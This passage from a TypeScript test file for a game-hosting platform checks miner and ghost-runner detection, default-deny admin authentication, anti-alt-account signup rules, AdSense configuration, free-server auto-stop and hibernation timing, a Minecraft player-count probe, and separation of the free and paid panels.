      expect(summary.findings.some((f) => f.pteroServerId === 201 && f.ruleCode === "MINER_SIGNATURE")).toBe(true);
      expect(summary.findings.some((f) => f.pteroServerId === 202 && f.ruleCode === "MINER_SIGNATURE")).toBe(true);
      expect(summary.findings.some((f) => f.pteroServerId === 203 && f.ruleCode === "GHOST_RUNNER")).toBe(true);
    } finally {
      poolSpy.mockRestore();
      nodesSpy.mockRestore();
      plansSpy.mockRestore();
      listServersSpy.mockRestore();
      listFilesSpy.mockRestore();
      liveResSpy.mockRestore();
      forceDeleteSpy.mockRestore();
      suspendSpy.mockRestore();
      if (prevUrl === undefined) delete process.env.PTERO_URL;
      else process.env.PTERO_URL = prevUrl;
      if (prevAppKey === undefined) delete process.env.PTERO_APPLICATION_API_KEY;
      else process.env.PTERO_APPLICATION_API_KEY = prevAppKey;
      if (prevClientKey === undefined) delete process.env.PTERO_CLIENT_API_KEY;
      else process.env.PTERO_CLIENT_API_KEY = prevClientKey;
    }
  });
});

describe("Master Admin API Routes — Default-Deny Authentication", () => {
  it("rejects unauthenticated requests to /api/admin/free-hosting, /promos, and /ptero-security", async () => {
    const freeRoute = await import("@/routes/api/admin/free-hosting");
    const promoRoute = await import("@/routes/api/admin/promos");
    const secRoute = await import("@/routes/api/admin/ptero-security");

    type HandlerMap = {
      GET?: (ctx: { request: Request }) => Promise<Response>;
      POST?: (ctx: { request: Request }) => Promise<Response>;
      DELETE?: (ctx: { request: Request }) => Promise<Response>;
    };
    const handlersOf = (r: { options: { server?: { handlers?: HandlerMap } } }) =>
      r.options.server!.handlers!;

    const r1 = await handlersOf(freeRoute.Route as never).GET!({
      request: new Request("https://sparrowx.net/api/admin/free-hosting"),
    });
    const r1Post = await handlersOf(freeRoute.Route as never).POST!({
      request: new Request("https://sparrowx.net/api/admin/free-hosting", { method: "POST" }),
    });
    const r1Del = await handlersOf(freeRoute.Route as never).DELETE!({
      request: new Request("https://sparrowx.net/api/admin/free-hosting?nodeId=1", { method: "DELETE" }),
    });
    const r2 = await handlersOf(promoRoute.Route as never).GET!({
      request: new Request("https://sparrowx.net/api/admin/promos"),
    });
    const r3 = await handlersOf(secRoute.Route as never).GET!({
      request: new Request("https://sparrowx.net/api/admin/ptero-security"),
    });
    const r3Post = await handlersOf(secRoute.Route as never).POST!({
      request: new Request("https://sparrowx.net/api/admin/ptero-security", { method: "POST" }),
    });

    expect(r1.status).toBe(401);
    expect(r1Post.status).toBe(401);
    expect(r1Del.status).toBe(401);
    expect(r2.status).toBe(401);
    expect(r3.status).toBe(401);
    expect(r3Post.status).toBe(401);
  });
});

describe("Advanced IP & Anti-Alt Account Detection Engine", () => {
  it("normalizes Gmail dot-trick, +alias, googlemail, and zero-width emails to catch alias alts", () => {
    expect(normalizeCanonicalEmail("Player.One+alt1@gmail.com")).toBe("playerone@gmail.com");
    expect(normalizeCanonicalEmail("playerone+alt2@googlemail.com")).toBe("playerone@gmail.com");
    expect(normalizeCanonicalEmail("user+test@sparrowx.net")).toBe("user@sparrowx.net");
    expect(normalizeCanonicalEmail("p.l\u200Ba.y.e.r+farm@gmail.com")).toBe("player@gmail.com");
  });

  it("blocks disposable temp-mail domains (including multi-level subdomains) while allowing legitimate domains", () => {
    expect(isDisposableEmailDomain("abc@mailinator.com")).toBe(true);
    expect(isDisposableEmailDomain("x@sub.yopmail.com")).toBe(true);
    expect(isDisposableEmailDomain("y@a.b.1secmail.com")).toBe(true);
    expect(isDisposableEmailDomain("z@bot.tempemail.co.za")).toBe(true);
    expect(isDisposableEmailDomain("foo@tempmail.com")).toBe(true);
    expect(isDisposableEmailDomain("bar@mail.tm")).toBe(true);
    expect(isDisposableEmailDomain("player@gmail.com")).toBe(false);
    expect(isDisposableEmailDomain("dev@sparrowx.net")).toBe(false);
  });

  it("extracts IPv4 /24 and IPv6 /48 subnets and ignores private/loopback ranges", () => {
    expect(extractIpSubnet("49.36.128.42")).toBe("49.36.128.0/24");
    expect(extractIpSubnet("::ffff:49.36.128.99")).toBe("49.36.128.0/24");
    expect(extractIpSubnet("2405:201:4001:abcd::1")).toBe("2405:201:4001::/48");
    expect(extractIpSubnet("127.0.0.1")).toBeNull();
    expect(extractIpSubnet("192.168.1.5")).toBeNull();
    expect(extractIpSubnet("10.10.10.2")).toBeNull();
  });

  it("decodes Discord snowflake account age accurately", () => {
    const discordEpoch = 1420070400000n;
    const nowMs = Date.UTC(2026, 11, 21);
    const fiveDaysAgoSnowflake = ((BigInt(nowMs - 5 * 86_400_000) - discordEpoch) << 22n).toString();
    const sixtyDaysAgoSnowflake = ((BigInt(nowMs - 60 * 86_400_000) - discordEpoch) << 22n).toString();
    expect(getDiscordAccountAgeDays(fiveDaysAgoSnowflake, nowMs)).toBe(5);
    expect(getDiscordAccountAgeDays(sixtyDaysAgoSnowflake, nowMs)).toBe(60);
    expect(getDiscordAccountAgeDays("invalid")).toBeNull();
  });

  it("blocks and auto-bans alt accounts across evasion, device, alias, IP, disposable mail, Discord age, and subnet flood", () => {
    const policy = {
      antiAltAutoBan: true,
      blockDisposableEmails: true,
      blockDeviceFingerprintAlts: true,
      blockMultiAccountIp: true,
      maxFreePerIp: 1,
      maxFreePerSubnet: 3,
      minDiscordAccountAgeDays: 14,
      blockVpnProxy: true,
    };
    const cleanBase = {
      email: "legitplayer@gmail.com",
      discordAccountAgeDays: 120,
      proxyFlags: [] as string[],
      bannedMatchClientIds: [] as string[],
      deviceOrCookieMatchClientIds: [] as string[],
      canonicalEmailMatchClientIds: [] as string[],
      exactIpClientCount: 0,
      exactIpMatchClientIds: [] as string[],
      subnetRecentClientCount: 0,
      policy,
    };

    // Clean user allowed
    expect(evaluateAntiAltSignals(cleanBase)).toMatchObject({ allowed: true, shouldAutoBan: false, code: "OK" });

    // Banned evasion -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, bannedMatchClientIds: ["c-ban"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "BANNED_ALT_EVASION",
    });

    // Gmail +alias alt -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, canonicalEmailMatchClientIds: ["c-orig"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "ALT_EMAIL_ALIAS",
    });

    // Same device / cookie alt -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, deviceOrCookieMatchClientIds: ["c-orig"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "ALT_DEVICE_MATCH",
    });

    // Disposable email -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, email: "bot@mailinator.com" })).toMatchObject({
      allowed: false,
      code: "DISPOSABLE_EMAIL",
    });

    // Brand-new Discord account -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, discordAccountAgeDays: 3 })).toMatchObject({
      allowed: false,
      code: "NEW_DISCORD_ALT",
    });

    // Tor / proxy header -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, proxyFlags: ["TOR_EXIT_NODE"] })).toMatchObject({
      allowed: false,
      code: "VPN_PROXY_BLOCKED",
    });

    // Exact IP limit reached -> block
    expect(
      evaluateAntiAltSignals({ ...cleanBase, exactIpClientCount: 1, exactIpMatchClientIds: ["c-1"] }),
    ).toMatchObject({ allowed: false, code: "IP_LIMIT_REACHED" });

    // /24 subnet flood -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, subnetRecentClientCount: 3 })).toMatchObject({
      allowed: false,
      code: "SUBNET_FLOOD_BLOCKED",
    });
  });
});

describe("Google AdSense — Free Services Only", () => {
  it("exports the exact AdSense publisher client ID and script URL", async () => {
    const { ADSENSE_CLIENT, ADSENSE_SCRIPT_SRC, ADSENSE_HEAD_META, ADSENSE_HEAD_SCRIPTS } = await import(
      "@/services/platform/lib/adsense"
    );
    expect(ADSENSE_CLIENT).toBe("ca-pub-5926090831336748");
    expect(ADSENSE_SCRIPT_SRC).toBe(
      "https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-5926090831336748",
    );
    expect(ADSENSE_HEAD_META[0]).toEqual({
      name: "google-adsense-account",
      content: "ca-pub-5926090831336748",
    });
    expect(ADSENSE_HEAD_SCRIPTS[0].src).toBe(ADSENSE_SCRIPT_SRC);
  });
});

describe("Free Hosting 12h No-Login Auto-Stop & Empty Server Auto-Hibernate", () => {
  it("shouldAutoStopForLoginInactivity triggers cleanly at the configured hour boundary", () => {
    const nowMs = Date.parse("2026-12-28T12:00:00.000Z");
    const createdAt = "2026-12-20T00:00:00.000Z";

    // 11h 59m ago -> keep running
    expect(
      shouldAutoStopForLoginInactivity({
        lastLoginAt: new Date(nowMs - (11 * 60 + 59) * 60_000).toISOString(),
        createdAt,
        loginInactivityHours: 12,
        nowMs,
      }),
    ).toBe(false);

    // 12h 01m ago -> stop
    expect(
      shouldAutoStopForLoginInactivity({
        lastLoginAt: new Date(nowMs - (12 * 60 + 1) * 60_000).toISOString(),
        createdAt,
        loginInactivityHours: 12,
        nowMs,
      }),
    ).toBe(true);

    // Custom 24h threshold
    expect(
      shouldAutoStopForLoginInactivity({
        lastLoginAt: new Date(nowMs - 18 * 3600_000).toISOString(),
        createdAt,
        loginInactivityHours: 24,
        nowMs,
      }),
    ).toBe(false);

    // Missing lastLoginAt falls back to createdAt
    expect(
      shouldAutoStopForLoginInactivity({
        lastLoginAt: null,
        createdAt: new Date(nowMs - 13 * 3600_000).toISOString(),
        loginInactivityHours: 12,
        nowMs,
      }),
    ).toBe(true);
  });

  it("shouldAutoDeleteForInactivity triggers cleanly after configured days (default 3d)", () => {
    const nowMs = Date.parse("2026-12-28T12:00:00.000Z");
    const createdAt = "2026-12-20T00:00:00.000Z";

    // 2d 23h 59m ago -> keep
    expect(
      shouldAutoDeleteForInactivity({
        lastLoginAt: new Date(nowMs - (3 * 86_400_000 - 60_000)).toISOString(),
        createdAt,
        inactivityDeleteDays: 3,
        nowMs,
      }),
    ).toBe(false);

    // 3d 0h 01m ago -> delete
    expect(
      shouldAutoDeleteForInactivity({
        lastLoginAt: new Date(nowMs - (3 * 86_400_000 + 60_000)).toISOString(),
        createdAt,
        inactivityDeleteDays: 3,
        nowMs,
      }),
    ).toBe(true);

    // Missing lastLoginAt falls back to createdAt
    expect(
      shouldAutoDeleteForInactivity({
        lastLoginAt: null,
        createdAt: new Date(nowMs - 4 * 86_400_000).toISOString(),
        inactivityDeleteDays: 3,
        nowMs,
      }),
    ).toBe(true);

    // Custom 7d threshold
    expect(
      shouldAutoDeleteForInactivity({
        lastLoginAt: new Date(nowMs - 5 * 86_400_000).toISOString(),
        createdAt,
        inactivityDeleteDays: 7,
        nowMs,
      }),
    ).toBe(false);
  });

  it("evaluateEmptyServerHibernate handles active, mark_idle, skip, hibernate, and unknown player counts", () => {
    const nowMs = Date.parse("2026-12-28T12:00:00.000Z");

    expect(
      evaluateEmptyServerHibernate({ playersOnline: null, idleEmptySince: null, idleSleepMinutes: 20, nowMs }),
    ).toBe("skip");

    expect(
      evaluateEmptyServerHibernate({
        playersOnline: 3,
        idleEmptySince: new Date(nowMs - 30 * 60_000).toISOString(),
        idleSleepMinutes: 20,
        nowMs,
      }),
    ).toBe("active");

    expect(
      evaluateEmptyServerHibernate({ playersOnline: 0, idleEmptySince: null, idleSleepMinutes: 20, nowMs }),
    ).toBe("mark_idle");

    expect(
      evaluateEmptyServerHibernate({
        playersOnline: 0,
        idleEmptySince: new Date(nowMs - 19 * 60_000).toISOString(),
        idleSleepMinutes: 20,
        nowMs,
      }),
    ).toBe("skip");

    expect(
      evaluateEmptyServerHibernate({
        playersOnline: 0,
        idleEmptySince: new Date(nowMs - 20 * 60_000).toISOString(),
        idleSleepMinutes: 20,
        nowMs,
      }),
    ).toBe("hibernate");
  });

  it("probeMinecraftJavaPlayers parses real MC SLP JSON packets for 0 and 3 online players", async () => {
    const net = await import("node:net");
    const { probeMinecraftJavaPlayers } = await import("@/services/game/server/game-player-probe.server");

    const encodeVarInt = (value: number): Buffer => {
      const bytes: number[] = [];
      let v = value >>> 0;
      do {
        let t = v & 0x7f;
        v >>>= 7;
        if (v !== 0) t |= 0x80;
        bytes.push(t);
      } while (v !== 0);
      return Buffer.from(bytes);
    };

    let mockPlayers = 0;
    const srv = net.createServer((socket) => {
      socket.once("data", () => {
        const jsonBuf = Buffer.from(JSON.stringify({ players: { online: mockPlayers, max: 20 } }), "utf8");
        const body = Buffer.concat([encodeVarInt(0x00), encodeVarInt(jsonBuf.length), jsonBuf]);
        const packet = Buffer.concat([encodeVarInt(body.length), body]);
        socket.write(packet);
      });
    });

    await new Promise<void>((resolve) => srv.listen(0, "127.0.0.1", resolve));
    const port = (srv.address() as { port: number }).port;

    try {
      mockPlayers = 0;
      const r0 = await probeMinecraftJavaPlayers("127.0.0.1", port, 2000);
      expect(r0).toEqual({ ok: true, protocol: "mc-java", playersOnline: 0 });

      mockPlayers = 3;
      const r3 = await probeMinecraftJavaPlayers("127.0.0.1", port, 2000);
      expect(r3).toEqual({ ok: true, protocol: "mc-java", playersOnline: 3 });
    } finally {
      await new Promise<void>((resolve) => srv.close(() => resolve()));
    }
  });

  it("isolates dedicated Free Hosting Pterodactyl target (free.game.sparrowx.net) without breaking paid panel", async () => {
    const prevUrl = process.env.PTERO_URL;
    const prevKey = process.env.PTERO_APPLICATION_API_KEY;
    const prevFreeUrl = process.env.PTERO_FREE_URL;
    const prevFreeKey = process.env.PTERO_FREE_APPLICATION_API_KEY;

    process.env.PTERO_URL = "https://game.panel.sparrowx.net";
    process.env.PTERO_APPLICATION_API_KEY = "ptla_paid_key_example_123456";
    process.env.PTERO_FREE_URL = "https://free.game.sparrowx.net/";
    process.env.PTERO_FREE_APPLICATION_API_KEY = "ptla_free_key_example_987654";

    try {
      const { freePanelConfig, freePanelUrl, hasDedicatedFreePanel, integrations, panelUrl } = await import(
        "@/services/platform/server/config.server"
      );
      const { getFreePteroTarget, getPaidPteroTarget } = await import("@/services/game/server/ptero.server");

      expect(panelUrl()).toBe("https://game.panel.sparrowx.net");
      expect(hasDedicatedFreePanel()).toBe(true);
      expect(freePanelUrl()).toBe("https://free.game.sparrowx.net");

      const cfg = freePanelConfig();
      expect(cfg.configured).toBe(true);
      expect(cfg.url).toBe("https://free.game.sparrowx.net");
      expect(cfg.appKey).toBe("ptla_free_key_example_987654");
      expect(integrations().freePterodactyl).toBe(true);

      const paidTarget = getPaidPteroTarget();
      const freeTarget = getFreePteroTarget();
      expect(paidTarget.baseUrl).toBe("https://game.panel.sparrowx.net");
      expect(paidTarget.appKey).toBe("ptla_paid_key_example_123456");
      expect(freeTarget.baseUrl).toBe("https://free.game.sparrowx.net");
      expect(freeTarget.appKey).toBe("ptla_free_key_example_987654");
    } finally {
      if (prevUrl === undefined) delete process.env.PTERO_URL;
      else process.env.PTERO_URL = prevUrl;
      if (prevKey === undefined) delete process.env.PTERO_APPLICATION_API_KEY;
      else process.env.PTERO_APPLICATION_API_KEY = prevKey;
      if (prevFreeUrl === undefined) delete process.env.PTERO_FREE_URL;
      else process.env.PTERO_FREE_URL = prevFreeUrl;
      if (prevFreeKey === undefined) delete process.env.PTERO_FREE_APPLICATION_API_KEY;
      else process.env.PTERO_FREE_APPLICATION_API_KEY = prevFreeKey;
    }
  });
});
